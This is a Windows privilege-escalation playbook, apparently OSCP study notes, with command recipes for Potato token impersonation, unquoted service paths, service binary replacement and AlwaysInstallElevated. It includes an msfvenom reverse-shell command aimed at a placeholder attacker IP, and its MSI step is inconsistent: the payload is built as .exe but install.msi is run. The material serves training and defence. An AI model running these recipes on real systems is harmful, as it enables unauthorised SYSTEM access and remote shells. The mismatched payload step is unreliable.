# Windows Privilege Escalation Playbook

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Privilege Escalation Methodology](01-privesc-methodology.md), [03-windows/06-windows-privesc.md](../03-windows/06-windows-privesc.md)  
> **Estimated Study Time:** 3 hours  
> **OSCP Relevance:** Critical (The operational playbook for achieving SYSTEM on Windows standalone targets)

---

## Learning Objectives
- [ ] Execute rapid, priority-ordered checks for Windows privilege escalation.
- [ ] Exploit token impersonation (`SeImpersonatePrivilege`) via Potato exploits.
- [ ] Exploit unquoted service paths and weak service permissions.
- [ ] Audit AlwaysInstallElevated and registry startup keys.
- [ ] Capture the required proof screenshot under `NT AUTHORITY\SYSTEM`.

---

## 1. What Is It?
The Windows Privilege Escalation Playbook is the tactical execution checklist used to systematically evaluate and exploit local privilege escalation vectors on Windows operating systems.

## 2. Why Does It Matter?
Windows features complex privilege structures. Having a prioritized playbook prevents spending hours browsing deep registry hives when an instant Potato exploit or unquoted service path is available.

## 3. How Does It Work?
### The 6-Step Windows Execution Playbook
```text
Step 1: Check Token Privileges (whoami /priv ──> Potato exploit?)
Step 2: Check Unquoted Service Paths (wmic service ──> icacls)
Step 3: Check Weak Service Binaries & Config (icacls on .exe, sc config)
Step 4: Check AlwaysInstallElevated Policy (reg query HKLM & HKCU)
Step 5: Check Stored Credentials (Unattend.xml, web.config, PowerShell history)
Step 6: Check Scheduled Tasks & Startup Folders (schtasks, shell:startup)
```

## 4. Technical Deep Dive
### High-Frequency Exploitation Recipes
#### 1. Token Impersonation (`SeImpersonatePrivilege`)
If `whoami /priv` shows `SeImpersonatePrivilege Enabled`:
```cmd
PrintSpoofer.exe -i -c cmd.exe
# or for newer systems (Windows 11 / Server 2022):
GodPotato-NET4.exe -cmd "cmd.exe /c whoami"
```
*Result*: Immediate `NT AUTHORITY\SYSTEM` prompt.

#### 2. Unquoted Service Path
1. Enumerate unquoted paths:
   ```cmd
   wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\" | findstr /i /v '"""'
   ```
2. Verify intermediate directory write permissions:
   ```cmd
   icacls "C:\Program Files\Target Software"
   ```
3. Drop payload as `Target.exe` and restart service:
   ```cmd
   sc stop TargetSvc
   sc start TargetSvc
   ```

#### 3. Weak Service Binary Permissions
1. Inspect permissions on service executable:
   ```cmd
   icacls "C:\Program Files\App\service.exe"
   ```
2. If `(W)` or `(F)` is granted to `Users`:
   ```cmd
   copy "C:\Program Files\App\service.exe" "C:\Program Files\App\service.exe.bak"
   copy /y shell.exe "C:\Program Files\App\service.exe"
   sc stop AppSvc && sc start AppSvc
   ```

#### 4. AlwaysInstallElevated
If both registry keys equal `1`:
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
Generate and install an elevated MSI payload:
```cmd
msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe -o [PAYLOAD-OMITTED].exe
msiexec /quiet /qn /i install.msi
```

## 5. Enumeration Perspective
Execute Step 1 (`whoami /priv`) immediately upon receiving any Windows shell. If the shell runs as a service account (`iis apppool`, `LOCAL SERVICE`), token impersonation is almost guaranteed.

## 6. Attack Perspective
Once `SYSTEM` is obtained:
```cmd
whoami                :: NT AUTHORITY\SYSTEM
hostname
ipconfig
type C:\Users\Administrator\Desktop\proof.txt
```
Capture the required proof screenshot immediately.

## 7. Defensive Perspective
Enclose service paths in quotes. Restrict permissions on application folders in `C:\Program Files`. Disable `AlwaysInstallElevated`. Remove unnecessary service privileges.

## 8. Real-World Example
An IIS web application shell running as `iis apppool\defaultapppool` was obtained via file upload. Running Step 1 (`whoami /priv`) revealed `SeImpersonatePrivilege`. Transferring and running `PrintSpoofer.exe -i -c cmd.exe` returned `NT AUTHORITY\SYSTEM` in 2 seconds.

## 9. Practical Lab Exercise
- **Objective**: Execute the 6-step Windows playbook against a lab target.
- **Procedure**:
  1. Open an interactive Windows shell.
  2. Follow Steps 1 through 5 in order.
  3. Validate `SYSTEM` execution and proof capture.

## 10. Common Mistakes
- Overlooking spaces in unquoted service paths.
- Forgetting to check `whoami /priv` before running lengthy automated scripts.

## 11. Related Concepts
- [03-windows/03-services.md](../03-windows/03-services.md)
- [03-windows/06-windows-privesc.md](../03-windows/06-windows-privesc.md)
- [Privilege Escalation Quick Reference](../15-cheatsheets/privesc.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To reliably achieve `SYSTEM` on Windows standalone targets.
### Where does it appear during enumeration?
Immediately upon establishing an interactive Windows shell.
### How could it become part of an attack path?
Escalating from `iis apppool` or standard user to `SYSTEM`.
### Which later OSCP topic depends on it?
Evidence capture, reporting, and lateral movement.

## 13. Key Takeaways
- Check `whoami /priv` first (Potato exploits).
- Inspect unquoted service paths and intermediate write permissions.
- Always backup original binaries before replacement.

## 14. Knowledge Check
1. What tool escalates `SeImpersonatePrivilege` on Windows 10/Server 2019?
2. What permissions in `icacls` output grant write access?

## Sources
- LOLBAS Project (lolbas-project.github.io).
- OffSec PEN-200 Windows Privilege Escalation.
